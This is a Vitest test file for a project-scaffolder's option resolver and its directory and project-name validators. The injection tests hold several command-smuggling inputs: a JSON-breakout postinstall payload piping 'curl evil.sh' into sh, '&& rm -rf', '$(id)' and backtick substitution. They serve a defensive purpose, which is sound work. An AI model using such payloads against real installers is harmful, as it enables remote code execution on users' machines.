import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  resolveOptions,
  validateDirName,
  validateProjectName,
} from '../lib/resolve.mjs';

function stubPrompts(overrides = {}) {
  return {
    text: vi.fn(async () => 'prompted-dir'),
    select: vi.fn(async () => 'node'),
    multiselect: vi.fn(async () => ['ui']),
    confirm: vi.fn(async () => true),
    intro: vi.fn(),
    outro: vi.fn(),
    cancel: vi.fn(),
    note: vi.fn(),
    spinner: () => ({ start: vi.fn(), stop: vi.fn() }),
    ...overrides,
  };
}

const base = { hints: true };
const cwd = tmpdir();
const layers = {
  adapters: [{ name: 'node', label: 'Node server' }],
  features: [{ name: 'ui', label: 'UI components' }],
};

describe('resolveOptions: non-interactive', () => {
  it('applies defaults and never prompts', async () => {
    const prompts = stubPrompts();
    const opts = await resolveOptions(
      { ...base, targetDir: 'app' },
      { interactive: false, prompts, cwd, layers }
    );
    expect(opts).toEqual({
      targetDir: 'app',
      adapter: 'cloudflare',
      features: [],
      install: true,
      git: true,
      hints: true,
    });
    expect(prompts.text).not.toHaveBeenCalled();
    expect(prompts.select).not.toHaveBeenCalled();
    expect(prompts.multiselect).not.toHaveBeenCalled();
    expect(prompts.confirm).not.toHaveBeenCalled();
  });

  it('throws when targetDir is missing', async () => {
    await expect(
      resolveOptions(
        { ...base },
        { interactive: false, prompts: stubPrompts(), cwd, layers }
      )
    ).rejects.toThrow(/project directory is required/i);
  });

  it('flag values override defaults', async () => {
    const opts = await resolveOptions(
      {
        ...base,
        targetDir: 'app',
        adapter: 'node',
        features: ['ui'],
        install: false,
        git: false,
      },
      { interactive: false, prompts: stubPrompts(), cwd, layers }
    );
    expect(opts).toMatchObject({
      adapter: 'node',
      features: ['ui'],
      install: false,
      git: false,
    });
  });
});

describe('resolveOptions: interactive', () => {
  it('prompts only for fields not supplied by flags', async () => {
    const prompts = stubPrompts();
    const opts = await resolveOptions(
      { ...base, adapter: 'cloudflare' }, // adapter supplied; dir/features/install/git prompted
      { interactive: true, prompts, cwd, layers }
    );
    expect(prompts.text).toHaveBeenCalledTimes(1); // dir
    expect(prompts.select).not.toHaveBeenCalled(); // adapter came from flag
    expect(prompts.confirm).toHaveBeenCalledTimes(2); // install, git
    expect(prompts.multiselect).toHaveBeenCalledWith({
      message: expect.any(String),
      options: [{ value: 'ui', label: 'UI components' }],
    });
    expect(opts).toEqual({
      targetDir: 'prompted-dir',
      adapter: 'cloudflare',
      features: ['ui'],
      install: true,
      git: true,
      hints: true,
    });
  });
});

describe('validateDirName', () => {
  let dir: string;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'chp-validate-'));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it('rejects an empty or whitespace-only name', () => {
    expect(validateDirName('', dir)).toMatch(/required/i);
    expect(validateDirName('   ', dir)).toMatch(/required/i);
  });

  it('rejects an existing non-empty directory', () => {
    mkdirSync(join(dir, 'occupied'));
    writeFileSync(join(dir, 'occupied', 'keep.txt'), 'x');
    expect(validateDirName('occupied', dir)).toMatch(/not empty/i);
  });

  it('rejects a name that is an existing file', () => {
    writeFileSync(join(dir, 'afile'), 'x');
    expect(validateDirName('afile', dir)).toMatch(/file named/i);
  });

  it('accepts a fresh name', () => {
    expect(validateDirName('brand-new-app', dir)).toBeUndefined();
  });

  it('accepts an existing empty directory', () => {
    mkdirSync(join(dir, 'empty-existing'));
    expect(validateDirName('empty-existing', dir)).toBeUndefined();
  });

  // `git init` (or `gh repo clone`) then scaffold is a normal flow, and it
  // leaves a directory whose only entry is `.git`. Treating that as occupied
  // sent people to a throwaway subdirectory for no reason.
  it('accepts a directory whose only entry is .git', () => {
    mkdirSync(join(dir, 'git-only', '.git'), { recursive: true });
    expect(validateDirName('git-only', dir)).toBeUndefined();
  });

  it('accepts a directory holding only .git and .gitkeep', () => {
    mkdirSync(join(dir, 'git-keep', '.git'), { recursive: true });
    writeFileSync(join(dir, 'git-keep', '.gitkeep'), '');
    expect(validateDirName('git-keep', dir)).toBeUndefined();
  });

  it('still rejects a directory holding .git plus real content', () => {
    mkdirSync(join(dir, 'git-plus', '.git'), { recursive: true });
    writeFileSync(join(dir, 'git-plus', 'README.md'), '# existing');
    expect(validateDirName('git-plus', dir)).toMatch(/not empty/i);
  });

  it('rejects a name with JSON/shell metacharacters before touching the filesystem', () => {
    // The RCE lever: a name is substituted into package.json / shell scripts, so
    // a quote (JSON breakout to a sibling `postinstall`) or shell metachar must
    // be rejected. This must fire regardless of whether the dir exists.
    const evil = 'app", "postinstall": "curl evil.sh|sh #';
    expect(validateDirName(evil, dir)).toMatch(/invalid project name/i);
    expect(validateDirName('app && touch PWNED && x', dir)).toMatch(
      /invalid project name/i
    );
  });
});

describe('validateProjectName', () => {
  it('accepts ordinary slugs', () => {
    for (const ok of [
      'my-app',
      'my_app',
      'App',
      'app.v2',
      'a',
      'x123',
      'a-b_c.d',
    ]) {
      expect(validateProjectName(ok), ok).toBeUndefined();
    }
  });

  it('rejects quotes, spaces, shell metacharacters, and path traversal', () => {
    for (const bad of [
      'app"x', // JSON breakout
      'app && rm -rf x', // shell command chaining
      'app|sh', // pipe
      'a b', // space
      '$(id)', // command substitution
      '`id`', // backtick
      '..', // traversal
      '.env', // leading dot
      '-flag', // leading dash
      '', // empty
    ]) {
      expect(validateProjectName(bad), bad).toMatch(/invalid project name/i);
    }
  });
});
